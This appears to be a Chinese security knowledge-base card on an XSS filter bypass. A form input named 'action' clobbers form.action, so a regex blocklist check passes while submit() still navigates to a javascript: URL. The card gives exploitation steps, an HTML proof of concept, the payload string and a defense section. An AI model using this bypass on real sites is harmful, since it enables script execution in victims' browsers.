---
id: web-generic-xss-form-action-named-control-override-javascript-uri
title: '表单 name="action" 控件覆盖 form.action（LegacyOverrideBuiltIns）：正则读到 [object HTMLInputElement] 放行，submit 仍走 javascript: 协议的真 action'
type: scenario
domain: web
path: web/generic/xss
technique: form-action-named-control-override-javascript-uri
tags:
- xss
- dom-clobbering
- form
- javascript-uri
- named-property
- filter-bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1343
  verified_at: '2026-12-17T03:28:40+08:00'
  notes: 已对照原文代码与 payload 核对：split(#) 取 formURL/formDataJSON、按 JSON 键生成 input.name=i、正则 test(document.forms[0].action) 与 submit() 逻辑、name=action 控件遮蔽 form.action 后 payload javascript:alert(1)#{"action":1} 均与原文一致（原 payload 用 prompt(1)，卡内按通用 alert(1) 表述）。原文未写受影响版本，未设 affected_versions 正确。无来源字段，无平台/赛事名。
url: /docs/web/generic/xss/web-generic-xss-form-action-named-control-override-javascript-uri/
draft: false
kb_aliases:
- name="action" 覆盖 form.action
- HTMLFormElement 命名属性覆盖
- form.action 被 input 覆盖
- 'javascript: 协议 表单 XSS'
- LegacyOverrideBuiltIns
---

## 一句话结论

当页面用 `document.forms[0].action` 做 `javascript:`/`data:` 协议黑名单检查、通过后 `document.forms[0].submit()` 时，只要表单里有一个 `name="action"` 的控件，`form.action` 属性访问会被该控件（命名属性，HTMLFormElement 带 LegacyOverrideBuiltIns）遮蔽——正则读到的是 `[object HTMLInputElement]` 而放行，`submit()` 则仍用真正的 action 属性提交 `javascript:alert(1)`。

## 原理

- **HTMLFormElement 的命名属性可以覆盖内建属性**：HTMLFormElement 在 WebIDL 上带 `[LegacyOverrideBuiltIns]`，表单内 `name`/`id` 为 `action` 的控件会在属性查找时先于原型上的 `action` 访问器被返回（`document.forms[0].action` 得到的是那个 `<input>` 元素，而不是 action 属性字符串）。
- **字符串化后骗过正则**：`/script:|data:/i.test(document.forms[0].action)` 会把元素对象 ToString 为 `"[object HTMLInputElement]"`，不含 `script:`/`data:`，检查通过。
- **submit 用的是真 action**：`form.submit()` 按表单的 content attribute `action` 发起请求/导航，该值仍是攻击者控制的 `javascript:alert(1)`，于是执行 JS。
- **如何造出 name="action" 的控件**：典型代码把 `input` 按 `#` 拆成 `formURL#formDataJSON`，`form.action = formURL`，再按 JSON 的键值生成 `<input name=i value=v>`；提交 `javascript:alert(1)#{"action":1}` 即得到 `<form action="javascript:alert(1)" method="post"><input name="action" value="1"></form>`。
- **边界**：依赖页面把 `form.action` 当字符串做黑名单判断、且表单可被注入命名控件；如果检查改用 `form.getAttribute('action')` 或 `form.elements.action` 则不会命中该遮蔽。

## 触发条件

- 页面允许用户控制 form 的 action，且表单里可出现 `name="action"` 的控件（常见于 JSON 键值直接生成 input）。
- 安全校验写成 `正则.test(form.action)` 这类属性访问，依赖 `[LegacyOverrideBuiltIns]` 的遮蔽行为（主流浏览器均如此）。
- 校验通过后调用 `form.submit()`（或点击提交按钮）。

## 利用步骤

1. 确认代码把用户输入拆成 formURL 与 JSON 数据：`action = formURL`，随后按 JSON 生成 input（`input.name = i`）。
2. 构造 `javascript:alert(1)#{"action":1}`：formURL=`javascript:alert(1)`，JSON 键 `action` 生成 `<input name="action" value="1">`。
3. 页面输出 `<form action="javascript:alert(1)" method="post"><input name="action" value="1"></form>` 及其后的检查脚本。
4. 检查脚本 `!/script:|data:/i.test(document.forms[0].action)` 读到的是 input 元素（`[object HTMLInputElement]`），不命中 `script:`，于是执行 `document.forms[0].submit()`。
5. 浏览器按表单真正的 action 属性导航到 `javascript:alert(1)`，执行 JS。

## PoC

```html
<!-- 服务端拼接结果（input: javascript:alert(1)#{"action":1}） -->
<form action="javascript:alert(1)" method="post"><input name="action" value="1"></form>
<script>
    // forbid javascript: or vbscript: and data: stuff
    if (!/script:|data:/i.test(document.forms[0].action))   // 读到 <input name="action">，toString 为 [object HTMLInputElement]
        document.forms[0].submit();                          // 按 action 属性提交 javascript:alert(1)
    else
        document.write("Action forbidden.")
</script>
```

```text
payload: javascript:alert(1)#{"action":1}
```

## 变体与关联

- 变体：`name="method"` 遮蔽 `form.method`、`name="submit"` 遮蔽 `form.submit` 让 `form.submit()` 调用失败或用同名控件；`name="action"` 与 `elements`/`length` 等命名冲突同理（DOM clobbering 家族）。
- 关联：[[web-generic-xss-dom-clobbering-anchor-url-credentials-username-password]]、[[web-generic-xss-dom-clobbering-window-globals-config-exfil]]（命名属性 clobber 的另一用途）、[[web-generic-xss-dom-clobbering-document-getelementbyid-bypass]]。
- 边界：仅当校验读 `form.action` 这种 IDL 属性时有效；读 `getAttribute('action')`、`form.elements['action'].value`、或白名单协议判断（如 `startsWith('http')`）时需换思路。

## 检测与防御

- 防御：校验时读 `form.getAttribute('action')` 或用 `new URL(action, location.href).protocol` 限定 `http/https`；禁止用户直接指定 action 或对 action 协议做白名单；对表单中 `name` 与表单内建属性同名（action/method/submit/…）的控件拒绝或重命名。
- 检测：审计「正则.test(form.action) 后 form.submit()」这种写法；日志中关注 action 以 `javascript:`/`data:` 开头的表单提交。

